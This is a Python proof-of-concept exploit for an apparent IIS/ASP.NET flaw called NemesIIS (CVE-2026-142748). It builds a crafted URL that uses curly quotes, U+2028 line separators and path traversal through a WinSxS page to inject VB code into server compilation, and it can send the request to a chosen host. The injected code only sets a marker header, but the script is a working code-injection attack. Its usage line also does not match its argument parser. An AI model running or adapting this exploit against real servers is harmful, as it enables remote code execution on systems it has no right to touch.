#!/usr/bin/env python3
"""Build the NemesIIS (CVE-2026-142748) marker request.

The payload closes the VB #ExternalSource string with a curly quote and injects
a Shared Sub New that sets an X-NemesIIS response header and ends the response.
It reproduces the decoded path from the post; only the characters the post
percent-encodes (curly quotes, U+2028, space, #) are escaped.

Usage:
    python3 poc.py                       # print the raw request
    python3 poc.py --send 192.168.121.141
"""
import argparse
import socket

LINE_SEP = "\u2028"
GADGET = (
    "/Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_"
    "4.0.15912.0_none_f151494915932ca3/default.aspx"
)
ESCAPES = {
    "\u201d": "%E2%80%9D",  # right double quotation mark
    "\u201c": "%E2%80%9C",  # left double quotation mark
    "\u2028": "%E2%80%A8",  # line separator
    " ": "%20",
    "#": "%23",
}


def payload_lines(marker: str):
    return [
        ":\u201d,1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        f"r.Headers(\u201cX-NemesIIS\u201d)=\u201c{marker}\u201d",
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ]


def build_path(marker: str = "deadbeef") -> str:
    body = LINE_SEP.join(payload_lines(marker)) + LINE_SEP + "'"
    return (
        "/(X(A))/"
        + body
        + "/..." * 8
        + GADGET
        + "/"
        + "s" * 42
        + "/..?"
        + "\\.." * 14
        + "?x"
    )


def encode(path: str) -> str:
    return "".join(ESCAPES.get(ch, ch) for ch in path)


def build_request(host: str = "192.168.121.141", marker: str = "deadbeef") -> bytes:
    target = encode(build_path(marker))
    return (
        f"GET {target} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")


def send(host: str, port: int = 80, marker: str = "deadbeef") -> None:
    request = build_request(host, marker)
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(request)
        chunks = []
        while True:
            data = sock.recv(65536)
            if not data:
                break
            chunks.append(data)
    response = b"".join(chunks)
    head, _, body = response.partition(b"\r\n\r\n")
    print(head.decode("latin-1", "replace"))
    if body:
        print(body.decode("latin-1", "replace")[:2000])


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="192.168.121.141")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--marker", default="deadbeef")
    ap.add_argument("--send", action="store_true")
    args = ap.parse_args()
    if args.send:
        send(args.host, args.port, args.marker)
    else:
        print(build_request(args.host, args.marker).decode("ascii"), end="")


if __name__ == "__main__":
    main()
